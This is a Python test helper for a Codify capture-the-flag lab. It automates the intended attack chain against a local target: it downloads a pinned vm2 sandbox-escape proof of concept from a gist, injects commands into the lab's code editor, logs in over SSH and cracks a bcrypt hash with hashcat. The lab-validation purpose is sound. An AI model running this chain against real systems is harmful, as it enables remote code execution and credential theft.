#!/usr/bin/env python3
"""Shared player-side helpers for the Codify Web-to-User acceptance stage."""
from __future__ import annotations

import json
import os
import re
import subprocess
import tempfile
from pathlib import Path

import paramiko
import requests

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
BASE_URL = os.environ.get("CODIFY_BASE_URL", "http://127.0.0.1:18080")
SSH_PORT = int(os.environ.get("CODIFY_SSH_PORT", "10022"))
VERSION = "1.0.0"
POC_URL = (
    "https://gist.githubusercontent.com/leesh3288/"
    "381b230b04936dd4d74aaf90cc8bb244/raw/"
    "d81fa7d550ab05bf8e97c83ca4b8cb801483a90e/"
    "vm2_3.9.16_sandbox_escape.md"
)

manifest = json.loads((LAB / "flags" / "releases" / f"{VERSION}.json").read_text())
credentials = json.loads((LAB / "credentials" / "releases" / f"{VERSION}.json").read_text())
USER_FLAG = manifest["flags"]["user"]
JOSHUA_PASSWORD = credentials["joshua_password"]
ROOT_PASSWORD = credentials["root_password"]  # assertion oracle only; never supplied to the target
EXPECTED_HASH = "$2a$12$SOn8Pf6z8fO/nVsNbAAequ/P6vLRJJl7gCUEiYBU2iLHn4G/p/Zw2"


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def upstream_payload(command: str) -> str:
    response = requests.get(POC_URL, timeout=20)
    require(response.status_code == 200, "pinned upstream CVE PoC could not be downloaded")
    match = re.search(r"const code = `([\s\S]*?)`", response.text)
    require(match is not None, "upstream CVE PoC format changed")
    payload = match.group(1)
    marker = "execSync('touch pwned')"
    require(marker in payload, "upstream CVE PoC command marker changed")
    replacement = "execSync(" + json.dumps(command) + ").toString()"
    return payload.replace(marker, replacement, 1)


def run_editor(code: str) -> str:
    response = requests.post(BASE_URL + "/run", json={"code": code}, timeout=20)
    require(response.status_code == 200, f"editor returned HTTP {response.status_code}")
    result = response.json()
    require(result.get("ok") is True, "editor reported an execution error: " + str(result.get("error")))
    return str(result.get("result", ""))


def connect_ssh(password: str) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="joshua",
        password=password,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
        allow_agent=False,
        look_for_keys=False,
    )
    return client


def ssh_command(client: paramiko.SSHClient, command: str, password: str | None = None,
                get_pty: bool = False, timeout: int = 30) -> tuple[str, str, int]:
    stdin, stdout, stderr = client.exec_command(command, get_pty=get_pty, timeout=timeout)
    if password is not None:
        stdin.write(password + "\n")
        stdin.flush()
        try:
            stdin.channel.shutdown_write()
        except Exception:
            pass
    out = stdout.read().decode("utf-8", "replace")
    err = stderr.read().decode("utf-8", "replace")
    return out, err, stdout.channel.recv_exit_status()


def crack_hash(hash_value: str) -> str:
    with tempfile.TemporaryDirectory(prefix="codify-hashcat-") as temp:
        hash_file = Path(temp) / "joshua.hash"
        output_file = Path(temp) / "cracked.txt"
        hash_file.write_text(hash_value + "\n", encoding="ascii")
        subprocess.run(
            [
                "hashcat", "-m", "3200", "-a", "0", "--force",
                "--potfile-disable", "--outfile", str(output_file),
                "--outfile-format", "2", str(hash_file),
                str(LAB / "tests" / "ci-wordlist.txt"),
            ],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            timeout=180,
            check=False,
        )
        require(output_file.is_file(), "Hashcat did not produce a recovered password")
        recovered = output_file.read_text(encoding="utf-8").splitlines()
        require(JOSHUA_PASSWORD in recovered, "Hashcat did not recover the expected password")
        return recovered[0]
